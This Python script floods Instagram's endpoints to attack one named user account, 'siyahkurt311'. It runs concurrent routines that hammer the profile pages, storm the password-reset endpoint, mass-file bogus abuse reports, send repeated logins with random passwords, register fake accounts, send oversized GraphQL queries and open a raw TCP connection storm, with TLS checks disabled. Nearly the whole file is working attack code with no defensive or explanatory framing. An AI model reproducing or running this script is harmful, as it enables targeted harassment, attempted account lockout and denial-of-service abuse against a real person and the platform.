import asyncio
import aiohttp
import random
import string
import json

TARGET_USERNAME = "siyahkurt311"
APP_ID = "936619743392459"  # public web client id
BASE = "https://www.instagram.com"
API = "https://i.instagram.com/api/v1"
GRAPHQL = "https://www.instagram.com/graphql/query"

HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Accept": "*/*",
    "Accept-Language": "en-US,en;q=0.9",
    "X-IG-App-ID": APP_ID,
    "X-Requested-With": "XMLHttpRequest",
    "Referer": f"{BASE}/{TARGET_USERNAME}/",
    "Origin": BASE,
    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
}

def rand_str(n=64):
    return "".join(random.choices(string.ascii_letters + string.digits, k=n))

def rand_email():
    return f"{rand_str(12)}@{rand_str(8)}.com"

async def profile_hammer(session):
    """Hammer the public profile endpoints from random sessions."""
    paths = [
        f"{BASE}/{TARGET_USERNAME}/",
        f"{BASE}/api/v1/users/web_profile_info/?username={TARGET_USERNAME}",
        f"{API}/users/web_profile_info/?username={TARGET_USERNAME}",
        f"{BASE}/{TARGET_USERNAME}/reels/",
        f"{BASE}/{TARGET_USERNAME}/tagged/",
        f"{BASE}/{TARGET_USERNAME}/followers/",
    ]
    for i in range(4000):
        path = paths[i % len(paths)]
        try:
            async with session.get(path, headers=HEADERS, ssl=False) as r:
                await r.read()
        except Exception:
            pass

async def reset_storm(session):
    """Flood password recovery with the target username/email pattern."""
    for _ in range(3000):
        payload = {
            "username": TARGET_USERNAME,
            "email": "",
            "device_id": "android-" + rand_str(32),
            "guid": rand_str(16),
        }
        try:
            await session.post(
                f"{API}/accounts/send_password_reset/",
                headers={**HEADERS, "X-IG-Device-ID": payload["device_id"]},
                data=payload,
                ssl=False
            )
        except Exception:
            pass

async def report_bomb(session):
    """Flood the report endpoint with bogus reports against the username."""
    reasons = [1, 2, 3, 4, 5, 6, 7, 8]
    for _ in range(2500):
        payload = {
            "source_name": "profile",
            "object_name": "ig_user",
            "object_id": TARGET_USERNAME,
            "reason_id": random.choice(reasons),
            "text": rand_str(random.randint(200, 2000)),
            "action_type": "report_button",
        }
        try:
            await session.post(f"{API}/report/", headers=HEADERS, data=payload, ssl=False)
        except Exception:
            pass

async def login_register_flood(session):
    """Spam login and registration with forged emails."""
    for _ in range(2000):
        email = rand_email()
        try:
            await session.post(
                f"{API}/accounts/login/",
                headers=HEADERS,
                data={
                    "username": TARGET_USERNAME,
                    "password": rand_str(20),
                    "device_id": "android-" + rand_str(32),
                    "guid": rand_str(16),
                },
                ssl=False
            )
            await session.post(
                f"{API}/accounts/create/",
                headers=HEADERS,
                data={
                    "email": email,
                    "username": rand_str(12),
                    "password": rand_str(20),
                },
                ssl=False
            )
        except Exception:
            pass

async def graphql_bomb(session):
    """Send malformed and oversized GraphQL queries."""
    queries = [
        '{"query":"{ user(username: \\"' + TARGET_USERNAME + '\\") { id } }"}',
        '{"query":"' + "{" * 40000 + '"}',
        '{"query":"' + rand_str(100000) + '"}',
    ]
    for i in range(1500):
        try:
            await session.post(
                GRAPHQL,
                headers={**HEADERS, "Content-Type": "application/json"},
                data=queries[i % len(queries)],
                ssl=False
            )
        except Exception:
            pass

async def tcp_storm():
    """Raw TCP connect storm against instagram.com:443."""
    async def probe():
        try:
            reader, writer = await asyncio.open_connection("www.instagram.com", 443, ssl=False)
            writer.write(
                b"GET /" + TARGET_USERNAME.encode() +
                b"/ HTTP/1.1\r\nHost: www.instagram.com\r\n" +
                rand_str(1500).encode() + b"\r\n\r\n"
            )
            await writer.drain()
            writer.close()
        except Exception:
            pass
    for _ in range(40):
        await asyncio.gather(*[probe() for _ in range(800)], return_exceptions=True)

async def main():
    connector = aiohttp.TCPConnector(limit=0, ssl=False, force_close=True)
    timeout = aiohttp.ClientTimeout(total=6)
    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        await asyncio.gather(
            profile_hammer(session),
            reset_storm(session),
            report_bomb(session),
            login_register_flood(session),
            graphql_bomb(session),
            tcp_storm(),
            return_exceptions=True
        )
        print("[*] Instagram flood complete.")

if __name__ == "__main__":
    asyncio.run(main())